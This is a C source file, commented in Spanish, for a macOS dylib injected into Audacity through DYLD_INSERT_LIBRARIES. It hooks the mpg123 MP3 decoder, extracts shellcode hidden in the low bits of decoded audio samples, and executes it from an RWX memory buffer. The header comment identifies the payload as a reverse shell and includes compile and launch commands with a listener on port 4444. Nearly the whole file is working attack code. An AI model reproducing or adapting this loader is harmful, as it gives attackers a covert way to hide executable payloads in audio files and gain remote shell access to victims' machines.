/*
 * hook.c — DYLD_INSERT_LIBRARIES interceptor para Audacity/mpg123
 *
 * Mecanismo: Esta dylib se inyecta en el proceso de Audacity vía:
 *   DYLD_INSERT_LIBRARIES=./hook.dylib
 *
 * Hooka mpg123_decode_frame() usando dlsym(RTLD_NEXT, ...) interposición.
 * Cuando el decoder produce samples PCM, extrae los LSBs y busca
 * el shellcode de reverse shell (155 bytes). Si lo detecta:
 *   1. mmap un buffer RWX
 *   2. Copia el shellcode extraído de los LSBs
 *   3. Ejecuta en un thread separado → reverse shell
 *
 * Compilar:
 *   clang -dynamiclib -o hook.dylib hook.c
 *
 * Uso:
 *   ./ID3c --port 4444 &
 *   DYLD_INSERT_LIBRARIES=./hook.dylib /Applications/Audacity.app/Contents/MacOS/Audacity input.mp3
 *
 * Autorizado: Security research en máquina local propia.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <sys/mman.h>
#include <unistd.h>
#include <pthread.h>
#include <mach-o/dyld.h>
#include <stdint.h>

// mpg123 return codes
#define MPG123_OK          0
#define MPG123_NEW_FORMAT  -11
#define MPG123_NEED_MORE   -10
#define MPG123_ERR         -1

// Nuestro shellcode: 155 bytes
#define SC_TOTAL_SIZE 155
#define SC_SIGNATURE_LEN 5

// Firma del shellcode: primeras instrucciones son
//   48 c7 c0 61 00 00 02  = mov rax, 0x2000061 (socket syscall)
// Usamos los primeros 5 bytes como firma
static const uint8_t sc_signature[SC_SIGNATURE_LEN] = {
    0x48, 0xc7, 0xc0, 0x61, 0x00
};

// Shellcode extraído de los LSBs (se guarda la primera vez que se detecta)
static uint8_t extracted_shellcode[SC_TOTAL_SIZE];
static int shellcode_found = 0;
static pthread_t exec_thread;
static pthread_mutex_t sc_mutex = PTHREAD_MUTEX_INITIALIZER;

// Tipo de función original
typedef int (*decode_frame_t)(void *mh, int64_t *num, unsigned char **audio, size_t *bytes);

// Puntero a la función original
static decode_frame_t real_decode_frame = NULL;

// Flag para evitar ejecución múltiple
static volatile int triggered = 0;

/*
 * Extrae 155 bytes de los LSBs de los samples PCM (int16)
 * Cada sample int16 aporta 1 bit en su LSB.
 * 155 bytes × 8 bits = 1240 samples necesarios.
 * Retorna 1 si se encontró la firma, 0 si no.
 */
static int extract_shellcode_from_pcm(const unsigned char *pcm, size_t pcm_bytes) {
    if (pcm_bytes < SC_TOTAL_SIZE * 2) {
        return 0;  // No hay suficientes samples
    }

    int16_t *samples = (int16_t *)pcm;
    size_t num_samples = pcm_bytes / 2;

    // Necesitamos al menos SC_TOTAL_SIZE * 8 = 1240 samples
    if (num_samples < SC_TOTAL_SIZE * 8) {
        return 0;
    }

    // Extraer bits LSB de cada sample
    uint8_t candidate[SC_TOTAL_SIZE];
    for (int i = 0; i < SC_TOTAL_SIZE; i++) {
        uint8_t byte = 0;
        for (int bit = 0; bit < 8; bit++) {
            int16_t sample = samples[i * 8 + bit];
            byte |= ((sample & 1) << bit);  // LSB first
        }
        candidate[i] = byte;
    }

    // Verificar firma
    if (memcmp(candidate, sc_signature, SC_SIGNATURE_LEN) == 0) {
        // Firma encontrada — guardar shellcode completo
        pthread_mutex_lock(&sc_mutex);
        if (!shellcode_found) {
            memcpy(extracted_shellcode, candidate, SC_TOTAL_SIZE);
            shellcode_found = 1;
            fprintf(stderr, "[HOOK] Shellcode detectado en LSBs del buffer PCM (%zu bytes)\n", pcm_bytes);
        }
        pthread_mutex_unlock(&sc_mutex);
        return 1;
    }

    return 0;
}

/*
 * Ejecuta el shellcode en un buffer RWX via mmap
 */
static void *exec_shellcode_thread(void *arg) {
    (void)arg;

    pthread_mutex_lock(&sc_mutex);

    if (!shellcode_found) {
        pthread_mutex_unlock(&sc_mutex);
        return NULL;
    }

    fprintf(stderr, "[HOOK] Ejecutando shellcode (%d bytes)...\n", SC_TOTAL_SIZE);

    // mmap un buffer RWX
    void *exec_buf = mmap(NULL, SC_TOTAL_SIZE + 4096,
                          PROT_READ | PROT_WRITE | PROT_EXEC,
                          MAP_PRIVATE | MAP_ANONYMOUS | MAP_JIT, -1, 0);

    if (exec_buf == MAP_FAILED) {
        fprintf(stderr, "[HOOK] mmap RWX falló\n");
        pthread_mutex_unlock(&sc_mutex);
        return NULL;
    }

    // Copiar shellcode
    memcpy(exec_buf, extracted_shellcode, SC_TOTAL_SIZE);

    pthread_mutex_unlock(&sc_mutex);

    // Ejecutar como función (void (*)(void))
    void (*func)(void) = (void (*)(void))exec_buf;
    func();

    // Si el shellcode retorna (no debería — es un shell)
    fprintf(stderr, "[HOOK] Shellcode retornó — limpiando\n");
    munmap(exec_buf, SC_TOTAL_SIZE + 4096);
    return NULL;
}

/*
 * Hook de mpg123_decode_frame
 *
 * Esta función reemplaza a la original vía DYLD interposición.
 * Se llama automáticamente cuando Audacity/mod-mpg123 decodifica frames MP3.
 */
int mpg123_decode_frame(void *mh, int64_t *num, unsigned char **audio, size_t *bytes) {
    // Llamar a la función original
    int result = real_decode_frame(mh, num, audio, bytes);

    // Solo verificar si el decode fue exitoso y hay datos de audio
    if (result == MPG123_OK && audio != NULL && *audio != NULL &&
        bytes != NULL && *bytes > (size_t)(SC_TOTAL_SIZE * 2) &&
        !triggered) {

        // Verificar si el buffer PCM contiene nuestro shellcode en los LSBs
        if (extract_shellcode_from_pcm(*audio, *bytes)) {
            triggered = 1;

            // Esperar un poco antes de ejecutar (dar tiempo al decode loop)
            usleep(100000);  // 100ms

            // Ejecutar shellcode en un thread separado
            pthread_create(&exec_thread, NULL, exec_shellcode_thread, NULL);
            pthread_detach(exec_thread);
        }
    }

    return result;
}

/*
 * Constructor — se ejecuta cuando la dylib es cargada
 * Obtiene el puntero a la función original via dlsym
 */
__attribute__((constructor))
static void hook_init(void) {
    // Obtener la función original
    real_decode_frame = (decode_frame_t)dlsym(RTLD_NEXT, "mpg123_decode_frame");

    if (real_decode_frame == NULL) {
        fprintf(stderr, "[HOOK] ERROR: No se pudo encontrar mpg123_decode_frame\n");
        fprintf(stderr, "[HOOK] libmpg123.dylib no está cargada — hook inactivo\n");
        return;
    }

    fprintf(stderr, "[HOOK] hook.c cargado — mpg123_decode_frame hookeado\n");
    fprintf(stderr, "[HOOK] Esperando MP3 con shellcode en LSBs...\n");
    fprintf(stderr, "[HOOK] Firma: %02x %02x %02x %02x %02x ... (%d bytes)\n",
            sc_signature[0], sc_signature[1], sc_signature[2],
            sc_signature[3], sc_signature[4], SC_TOTAL_SIZE);
}

/*
 * Destructor — se ejecuta cuando la dylib es descargada
 */
__attribute__((destructor))
static void hook_fini(void) {
    if (triggered) {
        // Esperar a que el thread de ejecución termine
        pthread_join(exec_thread, NULL);
    }
    fprintf(stderr, "[HOOK] hook.c descargada\n");
}
